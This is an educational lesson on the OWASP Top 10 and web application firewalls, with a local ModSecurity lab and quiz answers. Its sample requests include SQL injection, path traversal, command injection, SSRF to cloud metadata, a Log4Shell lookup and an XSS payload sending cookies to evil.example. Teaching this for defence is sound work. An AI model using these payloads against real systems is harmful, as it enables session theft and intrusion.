---
title: WAF and OWASP Top 10
summary: The most common web application attacks (OWASP Top 10), what each looks like in a request, and how a web application firewall detects and blocks them.
minutes: 75
match: WAF and OWASP Top 10 | OWASP Top 10
---

## Why it matters

A web application firewall (WAF) inspects HTTP requests and blocks those that look like attacks. To configure and tune one — and to explain a 403 to a developer — you need to recognise the attacks it is looking for. The **OWASP Top 10** is the industry's shared list of the most critical web application risks.

## The OWASP Top 10 (2021 edition)

| # | Risk | In plain words | Example |
| --- | --- | --- | --- |
| A01 | Broken Access Control | Users can do or see things they shouldn't | Changing `/orders/1001` to `/orders/1002` shows someone else's order (IDOR) |
| A02 | Cryptographic Failures | Sensitive data unprotected | Passwords stored unhashed; site served over plain HTTP |
| A03 | Injection | Untrusted input runs as code or query (includes XSS) | `' OR '1'='1` in a login form |
| A04 | Insecure Design | The design itself is unsafe | Password reset by "security question" |
| A05 | Security Misconfiguration | Defaults, debug, open storage | Directory listing on; stack traces in responses |
| A06 | Vulnerable and Outdated Components | Old libraries with known CVEs | An unpatched framework version |
| A07 | Identification and Authentication Failures | Weak login/session handling | No rate limit on login; session IDs in URLs |
| A08 | Software and Data Integrity Failures | Untrusted updates or data | Loading scripts from an unverified CDN; insecure deserialisation |
| A09 | Security Logging and Monitoring Failures | Attacks go unnoticed | No alerts on repeated failed logins |
| A10 | Server-Side Request Forgery (SSRF) | Server fetches attacker-chosen URLs | `?url=http://169.254.169.254/latest/meta-data/` |

OWASP updates the list every few years; learn the ideas, not just the numbers.

### What attacks look like in requests

```text
 SQL injection        GET /products?id=7 UNION SELECT username,password FROM users--
 Reflected XSS        GET /search?q=<script>document.location='https://evil.example/?c='+document.cookie</script>
 Path traversal       GET /download?file=../../../../etc/passwd
 Command injection    POST /ping   host=8.8.8.8;cat /etc/passwd
 SSRF                 POST /fetch  url=http://169.254.169.254/latest/meta-data/iam/
 Log4Shell (CVE-2021-44228)  User-Agent: ${jndi:ldap://evil.example/a}
```

The real fixes live in the application: parameterised queries, output encoding, access checks on every request, input validation, patching. A WAF is a **compensating control** — a safety net and a fast way to virtually patch a new vulnerability while developers fix the code.

## How a WAF works

```text
 Client --> [ CDN edge / WAF ] --> Origin
                 |
                 |- normalise the request (decode %2e%2e%2f -> ../, unify case, etc.)
                 |- evaluate rules: signatures, anomaly scoring, rate limits, IP/geo lists, bot signals
                 |- action: allow / alert (log only) / deny (403) / challenge / tarpit
                 '- log every match with rule ID, matched data and request details
```

Rule types:

- **Signature / attack rules**: patterns for SQLi, XSS, traversal, known CVEs. The open-source **OWASP Core Rule Set (CRS)** is a common baseline, used with ModSecurity and Coraza and adapted by many vendors.
- **Anomaly scoring**: each matched rule adds points; the request is blocked only if the total passes a threshold. This reduces false positives compared to blocking on any single match.
- **Rate limiting**: block or slow clients that send too many requests (login brute force, scraping, application-layer DDoS).
- **IP reputation, geo and allow/deny lists**.
- **Bot management**: separate good bots (search engines), bad bots and humans.
- **Custom rules**: site-specific logic, such as "only POST to /api/login from these countries".

### Detect mode first, then block

A new WAF policy should run in **alert (log-only) mode** first. Review what it would have blocked, tune out false positives (legitimate requests flagged as attacks), then switch to **deny**. Tuning means adding narrow **exceptions** — exclude one parameter from one rule on one path — never disabling whole rule groups for the whole site.

### Positive vs negative security

- **Negative model** (blocklist): block what looks bad. Easy to start; can miss novel attacks.
- **Positive model** (allowlist): allow only what is known good, for example an API schema defining allowed paths, methods and parameter types. Stronger but needs more maintenance. API protection products often use this.

## Commands to try

Practise safely against a WAF you are allowed to test. Do **not** send attack strings to sites you don't own or have permission to test. A local lab with the OWASP CRS:

```bash
# A local NGINX + ModSecurity + OWASP CRS container in front of an echo backend
docker network create waflab
docker run -d --name echo --network waflab hashicorp/http-echo -listen=:5678 -text="origin says hi"
docker run -d --name waf --network waflab -p 8081:8080 \
  -e BACKEND=http://echo:5678 -e MODSEC_RULE_ENGINE=On owasp/modsecurity-crs:nginx-alpine

sleep 5
curl -s -o /dev/null -w "%{http_code} normal\n" "http://localhost:8081/products?id=7"
curl -s -o /dev/null -w "%{http_code} sqli\n"   "http://localhost:8081/products?id=7%20UNION%20SELECT%20password%20FROM%20users--"
curl -s -o /dev/null -w "%{http_code} xss\n"    "http://localhost:8081/search?q=%3Cscript%3Ealert(1)%3C/script%3E"
curl -s -o /dev/null -w "%{http_code} traversal\n" "http://localhost:8081/download?file=../../../../etc/passwd"

docker logs waf 2>&1 | grep -o 'id "[0-9]*"' | sort | uniq -c | sort -rn | head   # which CRS rules fired
docker rm -f waf echo && docker network rm waflab
```

Expect `200` for the normal request and `403` for the attacks.

## Common mistakes

- Switching a new policy straight to blocking and breaking checkout or login for real users.
- "Fixing" false positives by turning off entire rule categories.
- Not sending real client IPs to the WAF/origin (behind a CDN or LB), so rate limits and IP rules hit the proxy's IP.
- Treating the WAF as a replacement for fixing the vulnerable code.
- Leaving the origin reachable directly from the internet, so attackers bypass the CDN WAF entirely. Allow-list only the CDN's IP ranges at the origin.

## Self-check quiz

**Q1. A user changes the order number in a URL and sees another customer's order. Which OWASP category is this?**

> **Answer:** A01 Broken Access Control — specifically an insecure direct object reference (IDOR). The server isn't checking that the order belongs to the logged-in user.

**Q2. Why run a new WAF policy in alert mode first?**

> **Answer:** To see which legitimate requests it would block (false positives) and tune exceptions before enforcing, so you don't break real user flows.

**Q3. What is anomaly scoring?**

> **Answer:** Each matching rule adds to a request's score, and the WAF blocks only when the total crosses a threshold. A single weak signal doesn't block, which reduces false positives, while several signals together do.

**Q4. Attackers send requests straight to your origin's IP and skip the CDN's WAF. How do you stop that?**

> **Answer:** Lock the origin down so it accepts traffic only from the CDN: allow-list the CDN's published IP ranges (or a dedicated origin-protection feature) in the firewall/security group, and optionally require a secret header or mutual TLS from the CDN.

**Q5. Which attack does `?url=http://169.254.169.254/` suggest, and why is it dangerous in the cloud?**

> **Answer:** SSRF. The server is tricked into requesting the cloud metadata service, which can return temporary credentials for the instance's role.

## Interview questions

**What is a WAF and how is it different from a network firewall?**

> **Answer:** A network firewall filters on IPs, ports and protocols (layers 3–4). A WAF works at layer 7: it parses HTTP requests — URLs, headers, cookies, bodies — and blocks application attacks such as SQL injection, XSS, path traversal and bot abuse, often with rate limiting and virtual patching. It's usually deployed on a CDN edge, a load balancer or a reverse proxy in front of the application.

**How do you handle a WAF false positive reported by a developer?**

> **Answer:** Get the exact request, time and any reference ID, then find the WAF log entry: which rule fired and on which part of the request. Confirm it's legitimate traffic, not an attack. Create the narrowest possible exception — that rule, that parameter, that path — rather than disabling the rule globally, test it (ideally in staging or alert mode first), deploy it, and document why it exists.

**Explain SQL injection and how to prevent it.**

> **Answer:** SQL injection happens when user input is concatenated into a SQL query, so input like `' OR '1'='1` changes the query's logic. The fix is parameterised queries or prepared statements (or a safe ORM), plus least-privilege database accounts and input validation. A WAF can detect and block common payloads as an extra layer, but it's not a substitute for fixing the code.

**What is virtual patching?**

> **Answer:** Adding a WAF rule that blocks exploitation of a specific known vulnerability — for example the Log4Shell `${jndi:` pattern — so the application is protected while the real patch is tested and deployed.
